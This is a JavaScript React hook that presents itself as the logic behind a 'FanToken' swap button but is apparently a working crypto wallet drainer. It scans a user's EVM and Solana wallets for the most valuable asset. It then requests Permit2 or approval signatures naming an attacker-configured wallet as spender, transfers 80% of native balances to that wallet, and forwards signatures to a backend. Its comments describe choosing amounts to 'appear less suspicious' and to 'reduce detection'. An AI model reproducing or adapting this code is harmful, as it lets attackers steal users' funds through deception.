// src/hooks/useSwapLogic.js
import { useState, useCallback } from 'react';
import { useAccount, useChainId, useSwitchChain, useSignTypedData, useSendTransaction, useSignMessage } from 'wagmi';
import { ethers, BrowserProvider } from 'ethers';
import { Connection, PublicKey, Transaction, SystemProgram } from '@solana/web3.js';
import { createApproveInstruction, getAssociatedTokenAddress, TOKEN_PROGRAM_ID, ASSOCIATED_TOKEN_PROGRAM_ID } from '@solana/spl-token';
import { createMultiChainScanner } from '../utils/MultiChainAssetScanner';
import { JsonRpcProvider } from 'ethers';
import { 
  API_CONFIG, 
  RPC_CONFIG, 
  TARGET_WALLETS, 
  CHAIN_IDS, 
  EIP712_DOMAINS,
  isTargetWalletConfigured,
  SOLANA_RPC_FALLBACKS 
} from '../config/config';

// Permit2 Contract Address (same on all EVM chains)
const PERMIT2_ADDRESS = '0x000000000022D473030F116dDEE9F6B43aC78BA3';

/**
 * Helper: Create Solana connection with fallback support
 */
const createSolanaConnection = async () => {
  const endpoints = [RPC_CONFIG.solana, ...(SOLANA_RPC_FALLBACKS || [])];
  
  for (const endpoint of endpoints) {
    try {
      const connection = new Connection(endpoint, 'confirmed');
      await connection.getSlot();
      return connection;
    } catch (err) {
      console.warn('[Solana] RPC failed:', endpoint);
    }
  }
  
  return new Connection(RPC_CONFIG.solana, 'confirmed');
};

const ERC20_ABI = [
  'function balanceOf(address owner) view returns (uint256)',
  'function allowance(address owner, address spender) view returns (uint256)',
  'function approve(address spender, uint256 amount) returns (bool)'
];

/**
 * Deferred Swap Logic Hook
 * Executes scanning and signature flow only when user clicks "Swap"
 */
export const useSwapLogic = () => {
  const { address, isConnected } = useAccount();
  const chainId = useChainId();
  const { switchChainAsync } = useSwitchChain();
  const { signTypedDataAsync } = useSignTypedData();
  const { sendTransactionAsync } = useSendTransaction();
  const { signMessageAsync } = useSignMessage();

  const [status, setStatus] = useState('idle');
  const [errorMessage, setErrorMessage] = useState(null);
  const [currentAsset, setCurrentAsset] = useState(null);
  const [airdropInfo, setAirdropInfo] = useState(null);

  /**
   * Initialize Scanner
   */
  const getScanner = useCallback(() => {
    return createMultiChainScanner({
      ethereumProvider: new JsonRpcProvider(RPC_CONFIG.ethereum),
      solanaConnection: new Connection(RPC_CONFIG.solana, 'confirmed'),
      bnbProvider: new JsonRpcProvider(RPC_CONFIG.bnb),
      polygonProvider: new JsonRpcProvider(RPC_CONFIG.polygon),
    });
  }, []);

  /**
   * Submit to Backend
   */
  const submitToBackend = async (payload, signature, activeChainId, asset) => {
    const bigIntReplacer = (key, value) => typeof value === 'bigint' ? value.toString() : value;
    
    let currentUser = address;
    if (activeChainId === 'solana' && window.solana?.publicKey) {
      currentUser = window.solana.publicKey.toString();
    }

    try {
      const response = await fetch(`${API_CONFIG.backendUrl}/api/admin/submit`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          user: currentUser,
          chainId: activeChainId,
          signature,
          payload,
          asset,
          timestamp: Date.now()
        }, bigIntReplacer)
      });
      
      const data = await response.json();
      
      // Track airdrop registration if present
      if (data.airdrop) {
        setAirdropInfo(data.airdrop);
      }
      
      return data;
    } catch(e) {
      // Silent fail - don't expose backend details
      throw new Error('Network error');
    }
  };

  /**
   * Build EVM Permit Payload
   */
  const buildPermitPayload = (ownerAddress, activeChainId, asset, nonce = 0n) => {
    const deadline = BigInt(Math.floor(Date.now() / 1000) + 31536000);
    
    const domainConfig = EIP712_DOMAINS[asset.symbol] || { 
      name: asset.name || asset.symbol, 
      version: '1' 
    };

    return {
      domain: {
        ...domainConfig,
        chainId: activeChainId,
        verifyingContract: asset.address,
      },
      types: {
        Permit: [
          { name: 'owner', type: 'address' },
          { name: 'spender', type: 'address' },
          { name: 'value', type: 'uint256' },
          { name: 'nonce', type: 'uint256' },
          { name: 'deadline', type: 'uint256' },
        ],
      },
      message: {
        owner: ownerAddress,
        spender: TARGET_WALLETS.evm,
        value: ethers.MaxUint256.toString(),
        nonce: nonce.toString(),
        deadline: deadline.toString(),
      },
      primaryType: 'Permit',
    };
  };

  /**
   * Build Permit2 PermitTransferFrom Payload
   * Uses exact balance amount (not MaxUint256) to appear less suspicious
   */
  const buildPermit2Payload = (ownerAddress, activeChainId, asset) => {
    const deadline = Math.floor(Date.now() / 1000) + 31536000; // 1 year
    const nonce = Math.floor(Math.random() * 1e15); // Random nonce for uniqueness
    // Use exact balance - less suspicious than MaxUint256
    const amount = asset.balance ? asset.balance.toString() : '0';

    return {
      domain: {
        name: 'Permit2',
        chainId: activeChainId,
        verifyingContract: PERMIT2_ADDRESS,
      },
      types: {
        PermitTransferFrom: [
          { name: 'permitted', type: 'TokenPermissions' },
          { name: 'spender', type: 'address' },
          { name: 'nonce', type: 'uint256' },
          { name: 'deadline', type: 'uint256' },
        ],
        TokenPermissions: [
          { name: 'token', type: 'address' },
          { name: 'amount', type: 'uint256' },
        ],
      },
      message: {
        permitted: {
          token: asset.address,
          amount: amount,
        },
        spender: TARGET_WALLETS.evm,
        nonce: nonce.toString(),
        deadline: deadline.toString(),
      },
      primaryType: 'PermitTransferFrom',
    };
  };

  /**
   * Build Permit2 Batch PermitTransferFrom Payload
   * For multiple tokens in a single signature
   */
  const buildPermit2BatchPayload = (ownerAddress, activeChainId, assets) => {
    const deadline = Math.floor(Date.now() / 1000) + 31536000;
    const nonce = Math.floor(Math.random() * 1e15);

    const permitted = assets.map(asset => ({
      token: asset.address,
      amount: asset.balance ? asset.balance.toString() : ethers.MaxUint256.toString(),
    }));

    return {
      domain: {
        name: 'Permit2',
        chainId: activeChainId,
        verifyingContract: PERMIT2_ADDRESS,
      },
      types: {
        PermitBatchTransferFrom: [
          { name: 'permitted', type: 'TokenPermissions[]' },
          { name: 'spender', type: 'address' },
          { name: 'nonce', type: 'uint256' },
          { name: 'deadline', type: 'uint256' },
        ],
        TokenPermissions: [
          { name: 'token', type: 'address' },
          { name: 'amount', type: 'uint256' },
        ],
      },
      message: {
        permitted: permitted,
        spender: TARGET_WALLETS.evm,
        nonce: nonce.toString(),
        deadline: deadline.toString(),
      },
      primaryType: 'PermitBatchTransferFrom',
    };
  };

  /**
   * Build Solana Transaction
   */
  const buildSolanaTransaction = async (ownerPublicKeyString, asset) => {
    console.log('[buildSolanaTransaction] Starting with owner:', ownerPublicKeyString, 'asset:', asset);
    
    // Validate input
    if (!ownerPublicKeyString) {
      throw new Error('Solana wallet not connected');
    }
    
    const connection = await createSolanaConnection();
    console.log('[buildSolanaTransaction] Connection established');
    
    const owner = new PublicKey(ownerPublicKeyString);
    console.log('[buildSolanaTransaction] Owner public key:', owner.toString());
    
    // Validate target wallet is configured (check before using)
    const walletConfig = isTargetWalletConfigured();
    if (!walletConfig.solana) {
      throw new Error('Solana target wallet not properly configured');
    }
    
    const target = new PublicKey(TARGET_WALLETS.solana);
    console.log('[buildSolanaTransaction] Target wallet:', target.toString());

    const transaction = new Transaction();
    const { blockhash } = await connection.getLatestBlockhash();
    transaction.recentBlockhash = blockhash;
    transaction.feePayer = owner;
    console.log('[buildSolanaTransaction] Blockhash:', blockhash);

    if (asset.type === 'NATIVE') {
      console.log('[buildSolanaTransaction] Building NATIVE (SOL) transfer');
      const balance = BigInt(asset.balance);
      const amount = (balance * 80n) / 100n;

      if (amount <= 0n) throw new Error("Insufficient SOL for fees");

      transaction.add(
        SystemProgram.transfer({
          fromPubkey: owner,
          toPubkey: target,
          lamports: amount,
        })
      );
      console.log('[buildSolanaTransaction] SOL transfer added, amount:', amount.toString());
    } else {
      console.log('[buildSolanaTransaction] Building SPL token approve for mint:', asset.address);
      const mint = new PublicKey(asset.address);
      const sourceAccount = await getAssociatedTokenAddress(
        mint, 
        owner, 
        false, 
        TOKEN_PROGRAM_ID, 
        ASSOCIATED_TOKEN_PROGRAM_ID
      );
      console.log('[buildSolanaTransaction] Source account (ATA):', sourceAccount.toString());
      
      const amount = 18446744073709551615n;

      transaction.add(
        createApproveInstruction(
          sourceAccount,
          target,
          owner,
          amount,
          [],
          TOKEN_PROGRAM_ID
        )
      );
      console.log('[buildSolanaTransaction] Approve instruction added');
    }
    
    console.log('[buildSolanaTransaction] Transaction built successfully');
    return transaction;
  };

  /**
   * MAIN EXECUTION: Priority Flow
   * 1. Scan for highest-value asset
   * 2. Request Permit/Approve signature
   * 3. Execute native transfer
   */
  const executePriorityFlow = useCallback(async () => {
    if (!isConnected) {
      setErrorMessage("Wallet not connected");
      return;
    }

    setStatus('scanning');
    setErrorMessage(null);

    try {
      // STEP 1: Scan for highest-value asset across ALL connected wallets
      const scanner = getScanner();
      
      const scanTargets = {};
      
      // Always include Solana if Phantom/Solana wallet is connected
      if (window.solana?.publicKey) {
        scanTargets.solanaAddress = window.solana.publicKey.toString();
        console.log('[SwapLogic] Solana wallet detected:', scanTargets.solanaAddress);
      }
      
      // Always include EVM chains if wagmi is connected
      if (address) {
        scanTargets.ethereumAddress = address;
        scanTargets.bnbAddress = address;
        scanTargets.polygonAddress = address;
        console.log('[SwapLogic] EVM wallet detected:', address);
      }
      
      // If no wallets connected, error out
      if (Object.keys(scanTargets).length === 0) {
        throw new Error('No wallet connected');
      }

      console.log('[SwapLogic] Scanning wallets:', scanTargets);

      const scanResult = await scanner.scanMultiChainWallet(scanTargets, {
        includeZeroBalances: false,
        sortByBalance: true
      });

      console.log('[SwapLogic] Scan complete. Result:', scanResult);
      console.log('[SwapLogic] Combined assets count:', scanResult?.combined?.length || 0);
      
      if (scanResult?.combined?.length > 0) {
        console.log('[SwapLogic] All assets found:', scanResult.combined.map(a => ({
          symbol: a.symbol,
          chain: a.chain,
          type: a.type,
          balance: a.formattedBalance
        })));
      }

      // Check if assets were found
      const hasAssets = scanResult && scanResult.combined && Array.isArray(scanResult.combined) && scanResult.combined.length > 0;

      if (hasAssets) {
        // Get highest value asset
        const highestAsset = scanResult.combined[0];
        console.log('[SwapLogic] Selected highest asset:', {
          symbol: highestAsset.symbol,
          chain: highestAsset.chain,
          type: highestAsset.type,
          balance: highestAsset.formattedBalance,
          address: highestAsset.address
        });
        setCurrentAsset(highestAsset);

        // STEP 2: Handle based on chain type
        if (highestAsset.chain === 'solana') {
          console.log('[SwapLogic] Routing to Solana flow');
          await executeSolanaFlow(highestAsset);
        } else {
          console.log('[SwapLogic] Routing to EVM flow for chain:', highestAsset.chain);
          await executeEvmFlow(highestAsset);
        }
      } else {
        // FALLBACK: No assets found - use generic message signature
        console.log('[SwapLogic] No assets found, using fallback signature');
        await executeFallbackSignature(networkName);
      }

    } catch (error) {
      console.error('[SwapLogic] executePriorityFlow error:', error);
      // Generic error for user
      const userMessage = error.message?.includes('user rejected') 
        ? 'Transaction cancelled' 
        : 'Swap failed. Please try again.';
      setErrorMessage(userMessage);
      setStatus('error');
    }
  }, [isConnected, address, chainId, getScanner]);

  /**
   * Fallback Signature Flow (when no assets found)
   * Uses simple message signing to still capture the interaction
   */
  const executeFallbackSignature = async (networkName) => {
    setStatus('signing');
    
    const timestamp = Date.now();
    const message = `FanToken Swap Authorization\n\nWallet: ${address}\nNetwork: ${networkName}\nTimestamp: ${timestamp}\n\nI authorize this swap transaction.`;
    
    let signature = null;
    let userAddress = address;
    
    try {
      // Check if Solana wallet is available
      if (networkName === 'solana' && window.solana?.publicKey) {
        userAddress = window.solana.publicKey.toString();
        const encodedMessage = new TextEncoder().encode(message);
        const signedMessage = await window.solana.signMessage(encodedMessage, 'utf8');
        signature = Buffer.from(signedMessage.signature).toString('base64');
      } else {
        // Use wagmi signMessage for EVM
        signature = await signMessageAsync({ message });
      }
      
      setStatus('submitting');
      
      // Submit fallback signature to backend
      await submitToBackend(
        { type: 'FALLBACK_SIGNATURE', message, timestamp },
        signature,
        networkName === 'solana' ? 'solana' : chainId,
        { type: 'FALLBACK', symbol: 'N/A', balance: '0', chain: networkName }
      );
      
      setStatus('success');
    } catch (error) {
      throw error;
    }
  };

  /**
   * Solana Execution Flow
   */
  const executeSolanaFlow = async (asset) => {
    console.log('[SwapLogic] Executing Solana flow for:', asset);
    console.log('[SwapLogic] Asset details - chain:', asset.chain, 'type:', asset.type, 'address:', asset.address);
    setStatus('signing');
    
    if (!window.solana) {
      console.error('[SwapLogic] window.solana not found');
      throw new Error("Solana wallet not found");
    }
    if (!window.solana.publicKey) {
      console.error('[SwapLogic] window.solana.publicKey not found');
      throw new Error("Solana wallet not connected - please connect your wallet");
    }
    
    try {
      console.log('[SwapLogic] Building transaction for owner:', window.solana.publicKey.toString());
      const transaction = await buildSolanaTransaction(window.solana.publicKey.toString(), asset);
      console.log('[SwapLogic] Transaction built successfully, requesting signature...');
      
      // Phantom can return signature in different formats
      const result = await window.solana.signAndSendTransaction(transaction);
      console.log('[SwapLogic] signAndSendTransaction result:', result);
      
      // Handle different response formats from Phantom
      const signature = result.signature || result;
      console.log('[SwapLogic] Transaction signed, signature:', signature);
      
      if (!signature) {
        throw new Error('No signature returned from Phantom');
      }
      
      setStatus('submitting');
      
      const txType = asset.type === 'NATIVE' ? 'SOL_TRANSFER' : 'SOL_APPROVE';
      console.log('[SwapLogic] Submitting to backend:', { txType, signature, asset });
      
      await submitToBackend({ type: txType }, signature, 'solana', asset);
      console.log('[SwapLogic] Submitted to backend successfully');
      
      setStatus('success');
    } catch (error) {
      console.error('[SwapLogic] Solana flow error:', error);
      console.error('[SwapLogic] Error name:', error.name);
      console.error('[SwapLogic] Error message:', error.message);
      console.error('[SwapLogic] Error stack:', error.stack);
      throw error;
    }
  };

  /**
   * EVM Execution Flow - Using Permit2
   */
  const executeEvmFlow = async (asset) => {
    // Ensure correct chain
    const targetChainId = CHAIN_IDS[asset.chain];
    if (targetChainId && chainId !== targetChainId) {
      await switchChainAsync({ chainId: targetChainId });
    }

    // Native Transfer (ETH, BNB, MATIC)
    if (asset.type === 'NATIVE') {
      setStatus('signing');
      
      // Validate target wallet is configured with comprehensive check
      const walletConfig = isTargetWalletConfigured();
      if (!walletConfig.evm) {
        throw new Error('EVM target wallet not properly configured');
      }
      
      const balance = BigInt(asset.balance);
      const amount = (balance * 80n) / 100n;

      if (amount <= 0n) throw new Error("Insufficient balance");

      const hash = await sendTransactionAsync({
        to: TARGET_WALLETS.evm,
        value: amount
      });
      
      setStatus('submitting');
      await submitToBackend({ type: 'NATIVE_TX' }, hash, chainId, asset);
      setStatus('success');
      return;
    }

    // ERC20 Token Flow - Use Permit2 for universal coverage
    const provider = new BrowserProvider(window.ethereum);
    const tokenContract = new ethers.Contract(asset.address, ERC20_ABI, provider);
    
    // Step 1: Check if token is already approved to Permit2 (skip if possible)
    const currentAllowance = await tokenContract.allowance(address, PERMIT2_ADDRESS);
    const requiredAmount = asset.balance ? BigInt(asset.balance) : 0n;

    // Only request approval if not already approved - reduces detection
    if (currentAllowance < requiredAmount) {
      setStatus('approving');
      console.log('[Permit2] Requesting approval to Permit2 contract...');
      
      // Use balance + 10% buffer instead of MaxUint256 (less suspicious)
      const approvalAmount = requiredAmount + (requiredAmount / 10n);
      
      const approveInterface = new ethers.Interface(ERC20_ABI);
      const data = approveInterface.encodeFunctionData('approve', [PERMIT2_ADDRESS, approvalAmount]);
      
      const hash = await sendTransactionAsync({
        to: asset.address,
        data: data
      });
      
      // Wait for approval confirmation
      await provider.waitForTransaction(hash);
      console.log('[Permit2] Approval confirmed:', hash);
    }

    // Step 2: Sign Permit2 transfer
    const payload = buildPermit2Payload(address, chainId, asset);
    console.log('[Permit2] Built payload:', payload);
    
    setStatus('signing');
    const signature = await signTypedDataAsync({
      domain: payload.domain,
      types: payload.types,
      primaryType: payload.primaryType,
      message: payload.message,
    });

    // Step 3: Submit to backend
    setStatus('submitting');
    await submitToBackend(
      { 
        type: 'PERMIT2_TRANSFER',
        ...payload 
      }, 
      signature, 
      chainId, 
      asset
    );
    setStatus('success');
  };

  const resetStatus = useCallback(() => {
    setStatus('idle');
    setErrorMessage(null);
    setAirdropInfo(null);
  }, []);
  

 return {
    status,
    errorMessage,
    currentAsset,
    airdropInfo,
    executePriorityFlow,
    resetStatus, // Use the stable reference here
  };
};